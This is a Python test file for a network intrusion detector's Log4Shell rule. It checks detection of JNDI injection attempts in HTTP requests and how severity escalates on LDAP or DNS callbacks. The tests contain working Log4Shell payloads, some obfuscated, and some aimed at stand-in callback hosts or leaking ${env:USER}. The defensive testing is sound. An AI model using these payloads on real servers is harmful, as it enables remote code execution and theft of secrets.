# tests/test_log4shell.py
"""Log4Shell denemesi ve geri bağlantı: SEC-LOG4SHELL-001."""
import pytest

import config
from modules.app_layer.http import read_http
from modules.models import PacketInfo, ThreatFinding, ThreatSeverity
from modules.threat_detector import ThreatDetector

T0 = 1_700_000_000.0
ATTACKER, SERVER = "203.0.113.5", "192.168.1.80"


def _packet(payload: bytes, offset=0.0, *, src=ATTACKER, dst=SERVER, sport=40000, dport=80, **overrides) -> PacketInfo:
    fields = {
        "id": 1, "epoch_time": T0 + offset, "src_ip": src, "dst_ip": dst, "is_ipv6": ":" in src,
        "network_protocol": "IPv6" if ":" in src else "IPv4", "transport_protocol": "TCP",
        "application_protocol": "HTTP", "length": len(payload) + 54, "src_port": sport, "dst_port": dport,
        "tcp_flags": "PA", "app": read_http(payload),
    }
    return PacketInfo(**(fields | overrides))


def _get(target: str, offset=0.0, *, agent="Mozilla/5.0 (X11; Linux x86_64)", **kwargs) -> PacketInfo:
    return _packet(f"GET {target} HTTP/1.1\r\nHost: a.test\r\nUser-Agent: {agent}\r\n\r\n".encode(), offset, **kwargs)


def _post(body: str, offset=0.0, *, target="/form", **kwargs) -> PacketInfo:
    return _packet(f"POST {target} HTTP/1.1\r\nHost: a.test\r\n\r\n{body}".encode(), offset, **kwargs)


def _reply(status: int, offset: float, *, src=ATTACKER, dst=SERVER, sport=40000) -> PacketInfo:
    """`src` isteği gönderen istemcidir; yanıt ona gider."""
    return _packet(f"HTTP/1.1 {status} X\r\n\r\n".encode(), offset, src=dst, dst=src, sport=80, dport=sport)


CALLBACK = "198.51.100.7"
ATTEMPT = f"/?x=${{jndi:ldap://{CALLBACK}:1389/a}}"
NAMED = "/?x=${jndi:ldap://${env:USER}.kotu.test/a}"
WINDOW = config.LOG4SHELL_CALLBACK_SECONDS


def _findings(packets) -> list[ThreatFinding]:
    return [f for f in ThreatDetector().detect(packets) if f.rule_id == "SEC-LOG4SHELL-001"]


def _syn(offset: float, *, src=SERVER, dst=CALLBACK, dport=1389, flags="S") -> PacketInfo:
    return _packet(b"", offset, src=src, dst=dst, sport=51000, dport=dport, tcp_flags=flags, app=None)


def _dns(name: str, offset: float, *, src=SERVER, dst="192.168.1.1", **overrides) -> PacketInfo:
    fields = {"transport_protocol": "UDP", "tcp_flags": None, "app": None, "dns_query_name": name}
    return _packet(b"", offset, src=src, dst=dst, sport=52000, dport=53, **(fields | overrides))


@pytest.mark.parametrize(("expression", "technique"), [
    ("${jndi:ldap://x.test/a}", "Düz JNDI ifadesi"),
    ("%24%7Bjndi:rmi://x.test/a%7D", "Düz JNDI ifadesi"),
    ("${JNDI:dns://x.test/a}", "Düz JNDI ifadesi"),
    ("${${lower:j}ndi:ldap://x.test/a}", "Gizlenmiş JNDI ifadesi"),
    ("${${::-j}${::-n}${::-d}${::-i}:${::-l}dap://x.test/a}", "Gizlenmiş JNDI ifadesi"),
    ("${${env:YOK:-j}ndi${env:YOK:-:}ldap://x.test/a}", "Gizlenmiş JNDI ifadesi"),
    ("${${upper:${lower:j}}ndi:ldap://x.test/a}", "Gizlenmiş JNDI ifadesi"),
    ("${${date:'j'}ndi:ldap://x.test/a}", "Gizlenmiş JNDI ifadesi"),
])
def test_expressions_in_target_and_user_agent(expression, technique):
    [in_target] = _findings([_get(f"/?x={expression}")])
    assert in_target.evidence["attack_techniques"] == [technique]
    assert in_target.severity is ThreatSeverity.MEDIUM

    if "%" not in expression:
        [in_agent] = _findings([_get("/", agent=expression)])
        assert in_agent.evidence["attack_techniques"] == [technique]


def test_body_field_name_and_host_are_read():
    assert len(_findings([_post("user=${jndi:ldap://x.test/a}")])) == 1
    assert len(_findings([_get("/?${jndi:ldap://x.test/a}=1")])) == 1
    assert len(_findings([_packet(b"GET / HTTP/1.1\r\nHost: ${jndi:ldap://x.test/a}\r\n\r\n")])) == 1


@pytest.mark.parametrize("target", [
    "/?x=${user.name}", "/?q=jndi:ldap+nedir", "/?t=${lower:jndi}", "/?p=$%7Bprice%7D", "/?x=${", "/?x=${${${",
])
def test_ordinary_templates_are_silent(target):
    assert _findings([_get(target)]) == []


def test_callback_makes_it_critical():
    [finding] = _findings([_get(ATTEMPT), _syn(5)])

    assert finding.severity is ThreatSeverity.CRITICAL
    assert finding.evidence["callback_connections"] == [f"{CALLBACK}:1389"]


def test_callback_window_end_is_exclusive():
    assert _findings([_get(ATTEMPT), _syn(WINDOW)])[0].severity is ThreatSeverity.MEDIUM
    assert _findings([_get(ATTEMPT), _syn(WINDOW - 0.5)])[0].severity is ThreatSeverity.CRITICAL


@pytest.mark.parametrize("packet", [
    _syn(-5),                                   # denemeden önce
    _syn(5, dport=443),                         # ifadede yazmayan port
    _syn(5, src="192.168.1.99"),                # hedef olmayan makine
    _syn(5, flags="PA"),                        # başlatan taraf bilinmiyor
    _syn(5, src=CALLBACK, dst=SERVER),          # ters yön
])
def test_unrelated_connections_are_not_callbacks(packet):
    assert _findings([_get(ATTEMPT), packet])[0].severity is ThreatSeverity.MEDIUM


def test_callback_to_a_name_is_found_through_dns():
    answer = _dns(
        "root.kotu.test", 2, src="192.168.1.1", dst=SERVER, dns_is_response=True,
        dns_answers=((CALLBACK, "root.kotu.test"),),
    )

    [queried] = _findings([_get(NAMED), _dns("root.kotu.test", 1)])
    [connected] = _findings([_get(NAMED), _dns("root.kotu.test", 1), answer, _syn(3, dport=389)])

    assert queried.severity is ThreatSeverity.HIGH
    assert queried.evidence["callback_dns_queries"] == ["root.kotu.test"]
    assert connected.severity is ThreatSeverity.CRITICAL


def test_unrelated_dns_is_ignored():
    packets = [_get(NAMED), _dns("baska.test", 1), _dns("root.kotu.test", 1, src="192.168.1.99")]

    assert _findings(packets)[0].severity is ThreatSeverity.MEDIUM


def test_unknown_part_does_not_match_every_name():
    assert _findings([_get("/?x=${jndi:ldap://${env:A}.com/a}"), _dns("ornek.com", 1)])[0].severity \
        is ThreatSeverity.MEDIUM


def test_callback_belongs_to_its_own_target():
    """Çok sunucuyu tarayan saldırganın denemelerinden yalnız geri bağlanan hedef yükselir."""
    packets = [_get(ATTEMPT), _get(ATTEMPT, 1, dst="192.168.1.81"), _syn(5)]

    severities = {finding.destination: finding.severity for finding in _findings(packets)}

    assert severities == {SERVER: ThreatSeverity.CRITICAL, "192.168.1.81": ThreatSeverity.MEDIUM}


def test_evidence_is_complete():
    packets = [_get(ATTEMPT), _reply(404, 1), _syn(2), _get("/temiz", 3), _reply(200, 4), _get(ATTEMPT, 6)]

    [finding] = _findings(packets)

    assert (finding.source, finding.destination, finding.timestamp) == (ATTACKER, SERVER, T0)
    assert finding.evidence == {
        "request_count": 2, "success_status_count": 0, "response_statuses": ["404 (1 kez)"],
        "attack_techniques": ["Düz JNDI ifadesi"], "web_hosts": ["a.test"],
        "sampled_requests": [f"GET / [yol] /?x=${{jndi:ldap://{CALLBACK}:1389/a}}"],
        "first_seen_epoch": T0, "last_seen_epoch": T0 + 6,
        "callback_connections": [f"{CALLBACK}:1389"], "callback_dns_queries": [],
    }


def test_reply_and_untimed_packets_are_ignored():
    assert _findings([_reply(200, 1)]) == []
    assert _findings([_get(ATTEMPT, epoch_time=0.0)]) == []


def test_ipv6():
    packets = [
        _get("/?x=${jndi:ldap://[2001:db8::7]:1389/a}", src="2001:db8::5", dst="2001:db8::80"),
        _syn(1, src="2001:db8::80", dst="2001:db8::7"),
    ]

    [finding] = _findings(packets)

    assert finding.severity is ThreatSeverity.CRITICAL
